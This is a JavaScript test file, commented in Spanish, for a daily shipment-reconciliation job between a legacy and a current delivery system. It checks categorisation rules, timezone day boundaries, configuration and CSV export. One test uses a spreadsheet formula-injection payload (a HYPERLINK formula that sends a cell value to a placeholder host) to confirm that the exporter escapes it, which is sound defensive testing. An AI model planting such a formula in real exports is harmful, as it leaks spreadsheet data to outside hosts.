// Conciliación diaria Legacy -> Current: reglas puras (sin base).

const test = require("node:test");
const assert = require("node:assert/strict");

const rec = require("../integrations/lightdata/reconciliation");
const job = require("../integrations/lightdata/reconciliationJob");

const since = "2026-10-15T16:00:00Z";
const base = { origen: "Directo", store_ids: [5], first_seen_at: "2026-10-20T10:00:00Z" };
const cat = (extra) => rec.categorize({ ...base, ...extra }, { since });

test("conciliación: exactamente una vez en Current", () => {
  assert.equal(cat({ ld_delivery_id: 7 }), "IN_CURRENT");
  assert.equal(cat({ ld_delivery_id: 7, mlref_delivery_id: 7, tracking_delivery_id: 7, ml_delivery_id: 7 }), "IN_CURRENT", "LightData y OAuth en el mismo Delivery");
  assert.equal(cat({ ld_delivery_id: 7, tracking_delivery_id: 9, ml_delivery_id: 9 }), "DUPLICATED", "OAuth creó otro");
  assert.equal(cat({ ld_delivery_id: 7, mlref_delivery_id: 9, ml_delivery_id: 9 }), "DUPLICATED");
  assert.equal(rec.CATEGORIES.DUPLICATED.missing, true, "un duplicado cuenta como problema");
  assert.equal(cat({ ml_delivery_id: 9 }), "UNLINKED");
});

test("conciliación: decisiones del rescate de OAuth sin Delivery son inconsistencias", () => {
  for (const decision of ["IMPORTED", "LINKED", "OAUTH_RECOVERED", "OAUTH_FALLBACK"]) assert.equal(cat({ decision }), "INCONSISTENT", decision);
  assert.equal(cat({ decision: "OAUTH_PENDING", origen: "MercadoLibre" }), "OAUTH_PENDING");
  assert.equal(cat({ decision: "SKIPPED_TERMINAL" }), "CLOSED_AT_SIGHT");
  assert.equal(cat({ first_seen_at: "2026-10-15T10:00:00Z" }), "BEFORE_ACTIVATION");
  assert.equal(rec.CATEGORIES.BEFORE_ACTIVATION.missing, false, "lo anterior a la activación no cuenta como faltante");
});

test("conciliación diaria: el día que toca, en hora de Buenos Aires", () => {
  // 05:59 de Buenos Aires del 20 = 08:59 UTC: todavía no
  assert.equal(job.dueDay(new Date("2026-10-20T08:59:00Z"), 6), null);
  // 06:00 de Buenos Aires del 20: toca el 19
  assert.equal(job.dueDay(new Date("2026-10-20T09:00:00Z"), 6), "2026-10-19");
  // 23:30 de Buenos Aires del 20 = 02:30 UTC del 21: sigue siendo el 19
  assert.equal(job.dueDay(new Date("2026-10-21T02:30:00Z"), 6), "2026-10-19");
  const { from, to } = job.dayRange("2026-10-19");
  assert.equal(from.toISOString(), "2026-10-19T03:00:00.000Z");
  assert.equal(to.toISOString(), "2026-10-20T03:00:00.000Z");
});

test("conciliación diaria: hora y encendido por variables", () => {
  assert.equal(job.hourOf({}), 6);
  assert.equal(job.hourOf({ LIGHTDATA_RECONCILIATION_HOUR: "8" }), 8);
  assert.equal(job.hourOf({ LIGHTDATA_RECONCILIATION_HOUR: "25" }), 6);
  assert.equal(job.isEnabled({}), true);
  assert.equal(job.isEnabled({ LIGHTDATA_RECONCILIATION_JOB: "false" }), false);
});

test("conciliación diaria: se guardan solo los envíos con problema", () => {
  const s = job.summarize({
    categories: [{ code: "IN_CURRENT", count: 2 }, { code: "DUPLICATED", count: 1 }, { code: "ERROR", count: 0 }],
    rows: [{ did: "1", category: "DUPLICATED", missing: true, tienda: "X" }, { did: "2", category: "UNLINKED", missing: false }],
  });
  assert.deepEqual(s.categories, { IN_CURRENT: 2, DUPLICATED: 1 });
  assert.deepEqual(s.missingRows.map((r) => [r.did, r.category]), [["1", "DUPLICATED"]]);
});

test("CSV de la corrida diaria con columnas propias", () => {
  const csv = rec.toCsv([{ did: "1", tienda: 'Bazar "X", Morón', category: "DUPLICATED" }], ["did", "tienda", "category"]);
  assert.equal(csv, 'did,tienda,category\n1,"Bazar ""X"", Morón",DUPLICATED\n');
});

test("CSV: un texto que Excel tomaría como fórmula sale con apóstrofo; números y booleanos no", () => {
  const filas = [
    { did: "did:1", cliente: '=HYPERLINK("http://x.example/?d="&A1,"ver")' },
    { did: "2", cliente: "+5491100000000" },
    { did: "3", cliente: "@SUM(1)" },
    { did: "4", cliente: "-1+1" },
    { did: "5", cliente: "\t=1+1" },
    { did: "6", cliente: "\r=1+1" },
    { did: -7, cliente: true },
  ];
  const csv = rec.toCsv(filas, ["did", "cliente"]);
  assert.equal(csv, [
    "did,cliente",
    'did:1,"\'=HYPERLINK(""http://x.example/?d=""&A1,""ver"")"',
    "2,'+5491100000000",
    "3,'@SUM(1)",
    "4,'-1+1",
    "5,'\t=1+1",
    '6,"\'\r=1+1"',
    "-7,true",
  ].join("\n") + "\n");
});
